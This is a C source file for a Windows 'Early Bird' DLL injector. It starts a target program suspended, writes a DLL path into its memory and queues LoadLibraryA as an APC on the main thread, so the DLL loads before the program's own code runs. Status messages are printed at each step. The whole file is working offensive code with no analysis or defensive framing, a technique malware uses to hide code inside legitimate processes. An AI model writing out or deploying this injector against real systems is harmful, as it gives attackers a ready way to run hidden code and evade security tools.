#include "earlybird_injector.h"
#include <windows.h>
#include <stdio.h>
#include <string.h>
#include "color_output.h"

BOOL EarlyBirdInject(const char* processPath, const char* dllPath) {
    colored_printf(COLOR_INFO, "[*] Target Process: %s\n", processPath);
    colored_printf(COLOR_INFO, "[*] DLL Path: %s\n", dllPath);

    colored_printf(COLOR_INFO, "[*] Creating suspended process...\n");
    STARTUPINFOA si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };

    if (!CreateProcessA(
        NULL,
        (LPSTR)processPath,
        NULL,
        NULL,
        FALSE,
        CREATE_SUSPENDED,
        NULL,
        NULL,
        &si,
        &pi))
    {
        colored_printf(COLOR_ERROR, "[!] CreateProcess failed, error: %lu\n", GetLastError());
        return FALSE;
    }
    colored_printf(COLOR_SUCCESS, "[+] Process created with PID: %lu, main thread ID: %lu\n",
        pi.dwProcessId, pi.dwThreadId);

    colored_printf(COLOR_INFO, "[*] Getting LoadLibraryA address...\n");
    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    if (!hKernel32) {
        colored_printf(COLOR_ERROR, "[!] GetModuleHandleA failed\n");
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }
    PAPCFUNC pfnLoadLibraryA = (PAPCFUNC)GetProcAddress(hKernel32, "LoadLibraryA");
    if (!pfnLoadLibraryA) {
        colored_printf(COLOR_ERROR, "[!] GetProcAddress failed\n");
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }
    colored_printf(COLOR_SUCCESS, "[+] LoadLibraryA at: %p\n", pfnLoadLibraryA);

    SIZE_T pathLen = strlen(dllPath) + 1;
    colored_printf(COLOR_INFO, "[*] Allocating %zu bytes in target process...\n", pathLen);
    LPVOID pRemoteBuf = VirtualAllocEx(pi.hProcess, NULL, pathLen,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pRemoteBuf) {
        colored_printf(COLOR_ERROR, "[!] VirtualAllocEx failed, error: %lu\n", GetLastError());
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }
    colored_printf(COLOR_SUCCESS, "[+] Remote buffer at: %p\n", pRemoteBuf);

    colored_printf(COLOR_INFO, "[*] Writing DLL path to remote memory...\n");
    if (!WriteProcessMemory(pi.hProcess, pRemoteBuf, dllPath, pathLen, NULL)) {
        colored_printf(COLOR_ERROR, "[!] WriteProcessMemory failed, error: %lu\n", GetLastError());
        VirtualFreeEx(pi.hProcess, pRemoteBuf, 0, MEM_RELEASE);
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }
    colored_printf(COLOR_SUCCESS, "[+] DLL path written.\n");

    colored_printf(COLOR_INFO, "[*] Queueing APC to main thread...\n");
    if (!QueueUserAPC(pfnLoadLibraryA, pi.hThread, (ULONG_PTR)pRemoteBuf)) {
        colored_printf(COLOR_ERROR, "[!] QueueUserAPC failed, error: %lu\n", GetLastError());
        VirtualFreeEx(pi.hProcess, pRemoteBuf, 0, MEM_RELEASE);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }
    colored_printf(COLOR_SUCCESS, "[+] APC queued to main thread\n");


    colored_printf(COLOR_INFO, "[*] Resuming thread...\n");
    DWORD resumeCount = ResumeThread(pi.hThread);
    if (resumeCount == (DWORD)-1) {
        colored_printf(COLOR_WARNING, "[!] ResumeThread failed, error: %lu\n", GetLastError());
    }
    else {
        colored_printf(COLOR_SUCCESS, "[+] Thread resumed (previous suspend count: %lu)\n", resumeCount);
    }


    colored_printf(COLOR_INFO, "[*] Waiting for DLL to be loaded...\n");
    DWORD waitResult = WaitForSingleObject(pi.hProcess, 3000);
    if (waitResult == WAIT_OBJECT_0) {
        colored_printf(COLOR_INFO, "[*] Target process exited unexpectedly\n");

        VirtualFreeEx(pi.hProcess, pRemoteBuf, 0, MEM_RELEASE);
    }
    else if (waitResult == WAIT_TIMEOUT) {
        colored_printf(COLOR_SUCCESS, "[+] Target process running (DLL should be loaded during initialization)\n");

    }

    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);

    colored_printf(COLOR_SUCCESS, "[+] Early Bird injection completed.\n");
    return TRUE;
}